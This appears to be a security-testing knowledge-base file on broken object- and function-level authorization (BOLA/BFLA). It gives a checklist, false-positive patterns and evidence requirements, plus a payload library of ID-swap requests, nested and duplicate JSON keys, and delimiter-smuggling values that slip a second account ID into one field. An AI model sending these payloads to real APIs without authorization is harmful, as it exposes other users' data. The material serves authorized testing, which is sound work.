# Broken Object/Function-Level Authorization (BOLA/BFLA) — vuln-class knowledge base

> Distilled 2026-11-09 from skills2 corpus + writeups corpus. Reference material only —
> NOT a confirmed finding. Promote any specific instance through the normal Exploitability
> Gate (AGENTS.md §10) before reporting.
>
> Narrower sibling of `idor.md`: this file is the raw ID/parameter-substitution payload
> library (API-shape agnostic); `idor.md` is the object-level case study/chain file;
> `403-bypass.md` is the HTTP-layer access-control bypass ladder. Use all three together.

## Attacker Model
Two authenticated accounts (UserA, UserB) at the SAME privilege level. Any endpoint that
accepts an object/user/group identifier is a candidate — BOLA if the object differs by
owner, BFLA if the *function* (verb/action) differs by role but isn't actually checked.

## Testing Checklist
- [ ] For every endpoint with an id-shaped param, replay UserA's token against UserB's id and vice versa
- [ ] Test every variant of HOW the id is carried: path segment, query string, JSON body, nested JSON, array-wrapped
- [ ] Test every combination of (own-id, victim-id) pairs when TWO ids are involved (user+account, group+user)
- [ ] Re-test with email address instead of numeric/UUID id — many APIs accept either
- [ ] Test group/org-scoped endpoints with cross-org id combos, not just cross-user

## Technique / Payload Library
Predictable ID:
```
GET /api/v1/account/2222   Token: UserA_token
GET /api/v1/account/3333   Token: UserA_token
```
ID combo (two identifiers that must both match — try all four combinations):
```
GET /api/v1/UserA/data/2222   Token: UserA_token   (expected: 200)
GET /api/v1/UserA/data/3333   Token: UserA_token   (cross id)
GET /api/v1/UserB/data/2222   Token: UserA_token   (cross user)
GET /api/v1/UserB/data/3333   Token: UserA_token   (cross both)
```
Integer-as-ID in body instead of path:
```
POST /api/v1/account/  Token: UserA_token  {"Account": 2222}
POST /api/v1/account/  Token: UserA_token  {"Account": [3333]}
```
Email-as-user-ID:
```
POST /api/v1/user/account  {"email":"UserA@email.com"}
POST /api/v1/user/account  {"email":"UserB@email.com"}
```
Group ID / group+user combo — same pattern as above but with `CompanyA`/`CompanyB`.
Nested-object wrapping to dodge a naive equality filter:
```
{"Account": 2222}                    -> baseline
{"Account": {"Account": 3333}}       -> wrapped, may skip the filter entirely
```
Multiple-objects-in-one-request (duplicate JSON keys — parser picks first or last; try both orders):
```
{"Account": 2222, "Account": 3333, "Account": 5555}
```
Delimiter smuggling inside a single field value (tests whether the backend parser splits on
a secondary delimiter the authz layer never re-validates):
```
{"Account": "2222%0d%0a1111"}   {"Account": "2222%0a1111"}   {"Account": "2222%0d1111"}
{"Account": "2222%001111"}      {"Account": [2222,1111]}      {"Account": "2222;1111"}
{"Account": "2222,1111"}        {"Account": "2222|1111"}      {"Account": "2222%0a%0dcc:1111"}
{"Account": "2222&1111"}        {"Account": "2222#%1111"}
```
Predictable/incrementing opaque token in body (treat any semi-structured token the same as an ID):
```
{"data":"DflK1df7jSdfa1acaa"}  ->  {"data":"DflK1df7jSdfa2dfaa"}
```

## Known False-Positive Patterns
- 200 OK with an empty array, redacted fields, or an "access denied" message inside a 200
  body is NOT a finding — verify the actual victim data is present, not just the status code.
- A resource that is genuinely public-by-design returning identical data to every account.

## Evidence Requirements
Two full request/response pairs (UserA baseline, UserB cross-access) showing the exact
identifier swap and the victim's real data/state-change in the response body.

## Related Writeups
- `direct-object-reference-idor-mass-assignment-response-to-request-injection-admin` (#506, ngalongc) — BOLA + mass assignment chained to admin escalation on the same endpoint.
- Uber `paymentProfileUuid` swap (#492) — a BOLA on a nested object reference buried inside a larger trip-booking payload, not the top-level resource id.

## Trending additions -- 2026-11-09 -- web research

OWASP Top 10 2025 confirms Broken Access Control stays #1 overall AND now explicitly folds BOLA
and BFLA into that top-ranked category by name (previously these lived mainly in the API-specific
OWASP list) — this file's content is now squarely top-priority by the general web OWASP ranking
too, not just the API-specific one. Also see `memory/targets/multi-tenant-isolation.md` for the
cross-TENANT (not just cross-user) variant of this same bug class in multi-tenant SaaS products.

## Sources
skills2: `Api Authorization/Authorization.md`, `hunt-idor/SKILL.md`, `web2-vuln-classes/SKILL.md` §1,§12.
Trending section (web, accessed 2026-11-09): [OWASP Top 10: Broken access control still tops app security list](https://www.theregister.com/2025/11/11/new_owasp_top_ten_broken/).
